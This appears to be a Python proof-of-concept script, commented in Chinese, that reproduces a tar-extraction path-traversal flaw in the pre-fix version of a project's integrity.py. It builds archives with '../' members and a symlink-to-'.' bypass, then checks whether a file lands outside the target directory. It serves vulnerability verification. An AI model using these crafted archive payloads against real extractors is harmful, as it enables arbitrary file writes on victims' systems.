#!/usr/bin/env python3
# coding: utf-8
"""对照实验：用「修复前」的 integrity.py 复现 kaot-20261207112609-001。

用法：python repro_vuln.py <path-to-original-integrity.py>

注意：PoC 的“逃逸到 dest 父目录”依赖 tarfile 的默认解压行为。
- Python <= 3.13：默认无 filter，原实现按 member.name 原始路径落盘，会逃逸；
- Python >= 3.14：标准库默认启用 data filter，会把 "d/../evil.txt" 规范化为
  "evil.txt" 写回 dest 内，从而“看起来没逃逸”，但这是标准库兜底而非本仓库修复。
  因此复核本漏洞请在 Python 3.9~3.13 上跑本脚本。

退出码：0 = 复现到逃逸；1 = 未复现；2 = 用法错误。
"""
import importlib.util
import io
import os
import shutil
import sys
import tarfile
import tempfile

USAGE = "用法: python repro_vuln.py <path-to-original-integrity.py>"


def load(path):
    """从文件路径加载“修复前”的 integrity 模块。"""
    spec = importlib.util.spec_from_file_location("orig_integrity", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def build(path, members):
    """按用例描述构造 tar.gz。"""
    with tarfile.open(path, "w:gz") as tf:
        for name, opt in members:
            info = tarfile.TarInfo(name)
            info.type = opt.get("type", tarfile.REGTYPE)
            info.mode = 0o644
            info.linkname = opt.get("linkname", "")
            data = opt.get("data")
            if data is not None:
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
            else:
                tf.addfile(info)


def run(mod, name, members):
    """执行单个用例，返回 (是否拒绝, [(文件落点, 路径), ...])。"""
    root = tempfile.mkdtemp(prefix="kaot_orig_")
    try:
        dest = os.path.join(root, "dest")
        os.makedirs(dest)
        archive = os.path.join(root, "a.tar.gz")
        build(archive, members)
        unsafe_error = getattr(mod, "UnsafeArchiveError", OSError)
        try:
            mod.safe_extract_tar(archive, dest)
            rejected = False
        except (unsafe_error, OSError, tarfile.TarError) as exc:
            rejected = True
            print(f"[{name}] 拒绝: {type(exc).__name__}: {exc}")
        evil = []
        for dirpath, _, files in os.walk(root):
            for fname in files:
                if fname != "evil.txt":
                    continue
                full = os.path.join(dirpath, fname)
                where = "IN_DEST" if full.startswith(dest + os.sep) else "OUTSIDE"
                evil.append((where, full))
        print(f"[{name}] rejected={rejected} evil={evil}")
        return rejected, evil
    finally:
        shutil.rmtree(root, ignore_errors=True)


def main():
    """跑两组用例，按“是否复现逃逸”返回退出码。"""
    if len(sys.argv) != 2:
        print(USAGE)
        return 2
    mod = load(sys.argv[1])
    print("case1 纯双点 a/../evil（无 symlink 依赖）")
    _, evil_dotdot = run(mod, "纯双点", [("a/", {"type": tarfile.DIRTYPE}),
                                        ("a/../evil.txt", {"data": b"PWNED"})])
    print("case2 symlink d->. + d/../evil（报告 PoC，需 POSIX symlink 权限）")
    _, evil_symlink = run(mod, "symlink绕过", [("d", {"type": tarfile.SYMTYPE, "linkname": "."}),
                                               ("d/../evil.txt", {"data": b"PWNED"})])
    escaped = [item for item in evil_dotdot + evil_symlink if item[0] == "OUTSIDE"]
    if escaped:
        print(f"\n复现成功：{len(escaped)} 处文件落在 dest 之外")
        return 0
    print("\n未复现逃逸：请确认使用的是修复前代码，且 Python <= 3.13")
    return 1


if __name__ == "__main__":
    sys.exit(main())
